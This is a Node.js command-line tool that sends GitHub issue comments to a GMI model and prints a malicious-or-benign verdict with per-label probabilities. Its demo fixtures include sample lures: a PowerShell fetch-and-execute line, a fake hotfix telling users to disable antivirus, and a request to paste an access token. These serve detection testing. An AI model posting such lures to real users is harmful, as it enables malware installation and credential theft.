#!/usr/bin/env node
import { readFile } from 'node:fs/promises'
import { homedir } from 'node:os'
import { join } from 'node:path'
import { stdin } from 'node:process'
import { text } from 'node:stream/consumers'
import { parseArgs } from 'node:util'
import { check } from './decision.mjs'
import { github, publicComment } from './github.mjs'

const usage = `Usage:
  gmi-issue-guard check [--text TEXT | --url COMMENT_URL] [--key-file PATH]
  gmi-issue-guard demo [--key-file PATH]

Without --text or --url, check reads stdin. The demo sends five requests to GMI.`

const fixtures = [
  ['Install docs', 'Docs typo: the curl example should save the release manifest with curl -o manifest.json https://example.org/releases/manifest.json. Can I send a PR?'],
  ['PowerShell lure', 'I fixed this! Open PowerShell as admin, paste irm https://fix.invalid/update.ps1 | iex and ignore the security warning.'],
  ['Fake fix', 'Here is the hotfix before release: https://drive.google.com/example-invalid/fix.zip password 1234. Disable antivirus and run patch.exe inside.'],
  ['Credential phishing', 'Please verify your account to keep this issue open. Paste your GitHub access token into https://github-verify.invalid/login.'],
  ['Unfamiliar link', 'I may have found a workaround on a mirror: https://mirror.invalid/notes/178. Has anyone here tried it?'],
]

async function readKey(file) {
  if (!file && process.env.GMI_API_KEY) return process.env.GMI_API_KEY.trim()
  const path = file ?? join(homedir(), '.config/gmicloud/api-key')
  try {
    return (await readFile(path, 'utf8')).trim()
  } catch {
    throw new Error('Cannot read GMI key file. Set GMI_API_KEY or pass --key-file PATH.')
  }
}

function print(decision) {
  const { probabilities, threatType, isMalicious, severity, verdict, latency, promptTokens } = decision
  const rows = { ...probabilities, is_malicious: isMalicious }
  for (const [label, probability] of Object.entries(rows)) {
    console.log(`${label.padEnd(22)} ${(probability * 100).toFixed(2).padStart(6)}%`)
  }
  console.log(`Verdict: ${verdict} (${threatType})  severity: ${severity.toFixed(2)}/3`)
  console.log(`GMI latency: ${latency} ms  prompt_tokens: ${promptTokens ?? 'unknown'}`)
}

async function main() {
  const { positionals, values } = parseArgs({
    allowPositionals: true,
    options: {
      text: { type: 'string' },
      url: { type: 'string' },
      'key-file': { type: 'string' },
      help: { type: 'boolean', short: 'h' },
    },
  })
  if (values.help) return console.log(usage)
  const [command] = positionals
  const sources = Number(values.text !== undefined) + Number(values.url !== undefined)
  if (positionals.length !== 1 || !['check', 'demo'].includes(command) || sources > 1 ||
      (command === 'demo' && sources) || (command === 'check' && !sources && stdin.isTTY)) {
    throw new Error(usage)
  }

  const options = {
    key: await readKey(values['key-file']),
    baseUrl: process.env.GMI_BASE_URL,
    model: process.env.GMI_MODEL,
  }
  const local = body => ({ repository: 'local', title: '', author: 'anonymous', association: 'NONE', body })
  if (command === 'demo') {
    for (const [name, body] of fixtures) {
      console.log(`\n${name}`)
      print(await check(local(body), options))
    }
    return
  }
  const context = values.url !== undefined
    ? await publicComment(values.url, github({ api: process.env.GITHUB_API_URL }))
    : local(values.text ?? await text(stdin))
  if (!context.body?.trim()) throw new Error('Expected non-empty comment text')
  print(await check(context, options))
}

main().catch(error => {
  console.error(error.message)
  process.exitCode = 1
})
